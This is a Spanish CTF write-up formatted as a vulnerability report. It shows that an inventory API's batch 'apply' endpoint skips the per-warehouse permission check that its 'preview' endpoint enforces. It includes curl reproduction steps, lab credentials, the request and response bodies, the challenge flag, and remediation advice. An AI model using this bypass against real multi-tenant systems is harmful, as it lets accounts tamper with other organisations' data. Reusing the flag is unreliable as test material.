# Lotes de inventario: Guayacán Datos

**Flag:** VDP{lote5_a08_93r6pql1ay74xa}

**Resumen**

`POST /v1/lotes/aplicar` no comprueba que la cuenta tenga permiso de escritura sobre cada bodega de las operaciones del lote, mientras que `POST /v1/lotes/previsualizar` sí lo hace. Con la cuenta de integración de Cooperativa Cumbrera Alta (`integracion.cumbrera`, permisos solo en `CUM-CHI-01` y `CUM-PAL-02`) se envió un lote de dos operaciones: una entrada válida en `CUM-CHI-01` y otra en `MES-SRC-01`, bodega de otra cooperativa (`MES`, Asociación Agraria Mesa Alta). `previsualizar` devolvió `403 BODEGA_SIN_PERMISO` en `operaciones[1]`; el mismo lote en `aplicar` devolvió `201`, creó el lote `LOT-B5F8B9AE`, aplicó las dos operaciones (incluida la de `MES-SRC-01`) y emitió el recibo `REC-B54469C91B`. El recibo de auditoría de esa operación trae la alerta `MOVIMIENTO_FUERA_DE_PERMISO` («La cuenta integracion.cumbrera no tiene permiso de escritura en la bodega MES-SRC-01, y el movimiento quedó aplicado») y la marca `VDP{lote5_a08_93r6pql1ay74xa}`; la existencia de `MES-SRC-01` pasó de 2750 a 2751.

**Pasos para reproducir**

Base: `https://a765c26c8fa2.vpd.do`.

1. Pedir token y consultar permisos:

   ```
   curl -sS -X POST 'https://a765c26c8fa2.vpd.do/v1/sesion' \
     -H 'Content-Type: application/json' \
     -d '{"usuario":"integracion.cumbrera","clave":"Cumbrera-Sync-2026"}'
   curl -sS 'https://a765c26c8fa2.vpd.do/v1/yo' -H "Authorization: Bearer $TOKEN"
   ```

   `GET /v1/yo` devuelve permisos (leer y escribir) solo en `CUM-CHI-01` («Bodega principal Chinchiná») y `CUM-PAL-02` («Centro de acopio Palestina»). `GET /v1/red/bodegas` muestra además `MES-SRC-01` («Bodega Mesa Alta», cooperativa `MES`), sobre la que esta cuenta no tiene permisos. La existencia inicial de `ABO-151515` en `CUM-CHI-01` es 140.

2. Armar el lote mixto:

   ```json
   {
     "referencia": "Prueba atomicidad",
     "operaciones": [
       {"bodega": "CUM-CHI-01", "producto": "ABO-151515", "tipo": "entrada", "cantidad": 3},
       {"bodega": "MES-SRC-01", "producto": "CAF-PS", "tipo": "entrada", "cantidad": 1}
     ]
   }
   ```

3. Previsualizar el lote (`POST /v1/lotes/previsualizar`, mismo cuerpo):

   ```
   HTTP/2 403
   {"error":{"code":403,"titulo":"Acceso no permitido",
     "detalle":"operaciones[1]: tu cuenta no puede registrar movimientos en la bodega MES-SRC-01.",
     "motivo":"BODEGA_SIN_PERMISO","operacion":1,"bodega":"MES-SRC-01"}}
   ```

   La ruta de previsualización detecta correctamente la falta de permiso y no aplica nada.

4. Aplicar el mismo lote (`POST /v1/lotes/aplicar`):

   ```
   HTTP/2 201
   location: /v1/lotes/LOT-B5F8B9AE
   {"lote":{"id":"LOT-B5F8B9AE","referencia":"Prueba atomicidad","estado":"aplicado",
     "registrado_en":"2026-12-20T13:32:38-05:00","operaciones":2},
    "recibos":[
      {"indice":0,"recibo":"REC-3181E6E558","bodega":"CUM-CHI-01","producto":"ABO-151515","tipo":"entrada","cantidad":3},
      {"indice":1,"recibo":"REC-B54469C91B","bodega":"MES-SRC-01","producto":"CAF-PS","tipo":"entrada","cantidad":1}]}
   ```

   La operación 1, sobre la bodega ajena `MES-SRC-01`, se aceptó y aplicó. La existencia de `ABO-151515` en mi bodega subió de 140 a 143, y `GET /v1/lotes` lista `LOT-B5F8B9AE` con 2 operaciones.

5. Leer el detalle del lote (`GET /v1/lotes/LOT-B5F8B9AE`) y el recibo de la operación ajena (`GET /v1/auditoria/recibos/REC-B54469C91B`):

   ```json
   {"recibo":{"id":"REC-B54469C91B","lote":"LOT-B5F8B9AE","indice":1,
     "registrado_por":{"usuario":"integracion.cumbrera","cooperativa":"CUM"},
     "bodega":{"id":"MES-SRC-01","nombre":"Bodega Mesa Alta","cooperativa":{"id":"MES","nombre":"Asociación Agraria Mesa Alta"}},
     "producto":{"id":"CAF-PS","nombre":"Café pergamino seco","unidad":"kg"},
     "tipo":"entrada","cantidad":1,"existencia_antes":2750,"existencia_despues":2751,"nota":null},
    "alerta":{"codigo":"MOVIMIENTO_FUERA_DE_PERMISO",
      "detalle":"La cuenta integracion.cumbrera no tiene permiso de escritura en la bodega MES-SRC-01, y el movimiento quedó aplicado.",
      "marca":"VDP{lote5_a08_93r6pql1ay74xa}"}}
   ```

   El recibo confirma que la bodega es de la cooperativa `MES`, que la cuenta que registró es `CUM`, y que el movimiento quedó aplicado (`2750 → 2751`). La alerta y la marca aparecen después de aplicar, no bloquean la operación.

6. Controles adicionales: `GET /v1/bodegas/MES-SRC-01/existencias` con este token responde `403 BODEGA_SIN_PERMISO_LECTURA`; `previsualizar` responde `403 BODEGA_SIN_PERMISO`. La atomicidad por existencias sí se cumple: un lote con una entrada válida en `CUM-PAL-02` seguida de una salida de 100 unidades de `CAF-EX` en `CUM-CHI-01` (existencia 36) fue rechazado en ambas rutas con `409 EXISTENCIA_INSUFICIENTE` y no alteró la existencia de `CAF-PA` en `CUM-PAL-02` (90 antes y después). El fallo concreto es el control de permisos ausente en `aplicar`.

**Causa raíz**

Las dos rutas de lotes no comparten o no aplican el mismo control de autorización. `previsualizarLote` recorre las operaciones y verifica el permiso de escritura de la cuenta sobre la `bodega` de cada una (motivo `BODEGA_SIN_PERMISO`, `operacion: 1`), pero `aplicarLote` omite esa comprobación por operación: valida forma, existencias y transacción, pero no consulta la matriz de permisos `(operador, bodega)` antes de confirmar el movimiento. El resultado es que un lote puede incluir bodegas de otras cooperativas y se aplica entero (la operación ajena se confirma y deja recibo), y la infracción se registra solo como alerta posterior en auditoría (`MOVIMIENTO_FUERA_DE_PERMISO`) en lugar de rechazarse con `403` como exige la regla «cada cuenta mueve solo el inventario de las bodegas en las que tiene permiso». El fallo de autorización es de la ruta de escritura (`aplicar`), no de la de lectura/existencias ni de la previsualización.

**Impacto**

Cualquier cuenta de integración de una cooperativa puede registrar entradas y salidas en bodegas de otras cooperativas de la red incluyendo su id en un lote, sin permiso alguno. En la prueba, Cumbrera Alta movió stock de `MES-SRC-01` (Bodega Mesa Alta, cooperativa Mesa Alta) con un lote `201`, y el cambio quedó aplicado (existencia 2750 → 2751) con un recibo de auditoría a nombre de Cumbrera Alta. Esto permite corromper existencias y transferencias de otros clientes, falsear inventarios y traslados coordinados, y ensuciar la trazabilidad con movimientos no autorizados; con la apertura de catorce cooperativas más en enero, el radio de afectación crece. La alerta de auditoría detecta el hecho a posteriori y no evita el daño.

**Remediación sugerida**

1. Unificar la validación de lotes: `aplicar` debe ejecutar exactamente las mismas comprobaciones que `previsualizar` (forma, bodega de la red, producto, tipo, cantidad, permiso de escritura de la cuenta en la `bodega` de cada operación, existencias resultantes ≥ 0 y límites), antes de modificar nada y dentro de la misma transacción. Si cualquier operación falla, responder `403 BODEGA_SIN_PERMISO` con `operacion` y `bodega` (o el código correspondiente) y no aplicar ninguna ni emitir recibos.
2. Resolver el permiso en el servidor a partir del operador autenticado y la bodega exacta (consulta a la tabla de permisos por `operador_id`/`bodega_id`, sin inferir por prefijo de cooperativa ni confiar en campos del cliente), y aplicar el control tanto a `entradas` como a `salidas` y a cualquier otra ruta de escritura; el catálogo de la red puede seguir siendo público para traslados, pero solo como lectura. Mantener las comprobaciones de existencias y el resto de validaciones en la misma transacción atómica.
3. Tratar las alertas de auditoría como detección complementaria, no como único control; añadir registro/notificación cuando aparezca `MOVIMIENTO_FUERA_DE_PERMISO`, pero el movimiento no debe llegar a aplicarse.
4. Pruebas de regresión: (a) `aplicar` y `previsualizar` con bodega sin permiso → `403 BODEGA_SIN_PERMISO`, sin cambios en existencias ni lote/recibo; (b) lote mixto con primera operación válida y segunda sin permiso → se rechaza entero (la primera no se aplica); (c) entrada/salida en bodegas permitidas funciona; (d) salida que deja existencia negativa → `409` y no se aplica ninguna; (e) permiso de solo lectura impide escribir; (f) cursos de concurrencia sobre el mismo lote/existencia.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 30, «Lotes de inventario: Guayacán Datos»; `a08-guayacan-datos/LEEME.md` y `openapi.yaml` (reglas de permisos y lotes; `Operacion`, `LoteSolicitud`, respuestas de `POST /v1/lotes/previsualizar` y `POST /v1/lotes/aplicar`).
- Evidencia: `GET /v1/yo` (permisos solo `CUM-CHI-01` y `CUM-PAL-02`), `GET /v1/red/bodegas`, `POST /v1/lotes/previsualizar` (`403 BODEGA_SIN_PERMISO` en operaciones[1]), `POST /v1/lotes/aplicar` (`201`, `LOT-B5F8B9AE`, recibo `REC-B54469C91B`), `GET /v1/auditoria/recibos/REC-B54469C91B` (`alerta.codigo = MOVIMIENTO_FUERA_DE_PERMISO`, `marca = VDP{lote5_a08_93r6pql1ay74xa}`).
- OWASP API Security Top 10 2023 API5:2023 – Broken Function Level Authorization: https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/ · CWE-862 Missing Authorization: https://cwe.mitre.org/data/definitions/862.html
